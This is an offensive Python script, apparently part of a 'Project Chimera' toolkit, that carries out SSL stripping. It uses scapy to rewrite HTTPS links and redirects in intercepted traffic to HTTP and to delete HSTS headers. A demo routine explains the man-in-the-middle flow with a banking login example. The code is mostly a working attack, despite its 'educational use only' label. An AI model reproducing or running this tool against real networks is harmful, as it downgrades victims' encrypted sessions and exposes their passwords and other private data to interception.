"""
Project Chimera - HSTS Bypass (SSL Stripping)
==============================================
Downgrades HTTPS connections to HTTP to intercept encrypted traffic.
Classic MITM technique for bypassing SSL/TLS.

EDUCATIONAL USE ONLY - For understanding MITM attacks.
"""

import scapy.all as scapy
from scapy.layers.http import HTTPRequest, HTTPResponse
import re
import argparse
from collections import defaultdict

# ==================== SSL STRIPPER ====================
class SSLStripper:
    """
    SSL Stripping Attack
    
    How it works:
    1. Victim requests HTTP page (e.g., http://site.com)
    2. Server redirects to HTTPS (302 -> https://site.com)
    3. WE intercept the redirect and change it back to HTTP
    4. We connect to server via HTTPS, relay to victim via HTTP
    5. Victim thinks they're on HTTP, we decrypt everything
    
    Limitations:
    - HSTS (HTTP Strict Transport Security) breaks this
    - Modern browsers remember HTTPS sites
    - Certificate warnings if victim goes directly to HTTPS
    """
    
    def __init__(self, interface=None):
        self.interface = interface
        self.https_links = []
        self.stripped_count = 0
        self.seen_hosts = set()
    
    def process_packet(self, packet):
        """Process HTTP responses, strip HTTPS links"""
        scapy_packet = scapy.IP(packet.get_payload()) if hasattr(packet, 'get_payload') else packet
        
        # Only process packets with Raw layer (HTTP content)
        if not scapy_packet.haslayer(scapy.Raw):
            return packet if hasattr(packet, 'accept') else None
        
        try:
            payload = scapy_packet[scapy.Raw].load.decode(errors='ignore')
            
            # Look for HTTPS links
            https_pattern = re.compile(r'https://')
            if https_pattern.search(payload):
                # Replace https:// with http://
                modified_payload = https_pattern.sub('http://', payload)
                
                # Count replacements
                original_count = len(https_pattern.findall(payload))
                if original_count > 0:
                    self.stripped_count += original_count
                    print(f"[!] Stripped {original_count} HTTPS links")
                
                # Update packet
                scapy_packet[scapy.Raw].load = modified_payload.encode()
                
                # Delete checksums for recalculation
                del scapy_packet[scapy.IP].len
                del scapy_packet[scapy.IP].chksum
                if scapy_packet.haslayer(scapy.TCP):
                    del scapy_packet[scapy.TCP].chksum
                
                if hasattr(packet, 'set_payload'):
                    packet.set_payload(bytes(scapy_packet))
            
            # Also modify Location headers in redirects
            if 'Location: https://' in payload:
                modified_payload = payload.replace('Location: https://', 'Location: http://')
                scapy_packet[scapy.Raw].load = modified_payload.encode()
                print(f"[!] Modified HTTPS redirect to HTTP")
                
                if hasattr(packet, 'set_payload'):
                    packet.set_payload(bytes(scapy_packet))
        
        except Exception as e:
            pass
        
        if hasattr(packet, 'accept'):
            packet.accept()
        return scapy_packet
    
    def strip_hsts_header(self, packet):
        """Remove Strict-Transport-Security header from responses"""
        if not packet.haslayer(scapy.Raw):
            return packet
        
        try:
            payload = packet[scapy.Raw].load.decode(errors='ignore')
            
            # Remove HSTS header
            hsts_pattern = re.compile(r'Strict-Transport-Security:.*?\r\n', re.IGNORECASE)
            if hsts_pattern.search(payload):
                modified = hsts_pattern.sub('', payload)
                packet[scapy.Raw].load = modified.encode()
                print("[!] Removed HSTS header")
        
        except:
            pass
        
        return packet
    
    def demonstrate(self):
        """Show how SSL stripping works"""
        print("=" * 60)
        print("  PROJECT CHIMERA - SSL Stripping / HSTS Bypass")
        print("=" * 60)
        
        print("\n[*] SSL Stripping Attack Flow:")
        print()
        print("  Normal HTTPS Request:")
        print("  ┌────────┐        ┌────────┐")
        print("  │ Victim │--TLS-->│ Server │")
        print("  └────────┘        └────────┘")
        print("       (Encrypted - We can't read)")
        print()
        print("  After SSL Strip:")
        print("  ┌────────┐ HTTP  ┌──────────┐ HTTPS ┌────────┐")
        print("  │ Victim │------>│ Attacker │------>│ Server │")
        print("  └────────┘       └──────────┘       └────────┘")
        print("       (Plain text!)   (We relay encrypted)")
        print()
        
        print("[*] What we modify:")
        print("  1. Response links: https://bank.com -> http://bank.com")
        print("  2. Redirects: Location: https://... -> Location: http://...")
        print("  3. Remove: Strict-Transport-Security headers")
        print()
        
        print("[*] Why it sometimes fails:")
        print("  - HSTS Preload: Browser remembers HTTPS-only sites")
        print("  - User types https:// directly")
        print("  - Mobile apps with certificate pinning")
        print()
        
        # Demo replacement
        sample_html = '''
        <html>
        <body>
          <a href="https://secure-bank.com/login">Login</a>
          <img src="https://cdn.example.com/logo.png">
        </body>
        </html>
        '''
        
        print("[*] Sample Stripping:")
        print("  BEFORE:")
        print('    <a href="https://secure-bank.com/login">')
        print("  AFTER:")
        print('    <a href="http://secure-bank.com/login">')
        print()
        print("[*] Now victim's browser makes HTTP request -> We see password!")


# ==================== MAIN ====================
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="SSL Stripper")
    parser.add_argument("--demo", action="store_true", help="Demo mode")
    parser.add_argument("-i", "--interface", help="Network interface")
    args = parser.parse_args()
    
    stripper = SSLStripper(args.interface)
    stripper.demonstrate()
